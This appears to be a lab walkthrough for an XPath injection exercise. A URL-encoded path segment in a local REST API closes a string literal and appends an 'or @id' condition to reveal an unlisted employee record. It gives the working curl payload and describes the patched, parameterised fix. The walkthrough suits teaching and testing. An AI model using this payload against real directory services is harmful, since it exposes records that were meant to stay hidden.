# REST-01 · Site directory API: injection through a path segment

**Goal:** make the site directory API return the unlisted employee Felix Hartmann (E1196).
**Engine:** libxml2 2.14.6 through lxml 6.2.1, XPath 1.0. **API:** Workplace REST API, `http://127.0.0.1:8780/api/v2`.

1. Read `/developers/workplace-api` and the OpenAPI document `/api/v2/openapi.json`. Get a token:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

2. List the colleagues at a site:

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" http://127.0.0.1:8780/api/v2/sites/TOR/employees
   ```

3. The service builds `/directory/employee[@listed='true' and location/@site='{site}']`. The site comes from the
   **path**: the portal URL-decodes it, so `%27` arrives as a quote. A `/`, even written `%2F`, splits the path into
   another route (404), so the payload has to work without one.
4. Close the literal and add a condition of your own:

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" "http://127.0.0.1:8780/api/v2/sites/x%27%20or%20@id=%27E1196/employees"
   ```

   The predicate becomes `@listed='true' and location/@site='x' or @id='E1196'`. `and` binds tighter than `or`, so it
   reads `(… and …) or @id='E1196'`, and Felix Hartmann is in the JSON. The lab is solved.
5. The patched build accepts only the three site codes and binds the value as `$site`: the same request is a 404.
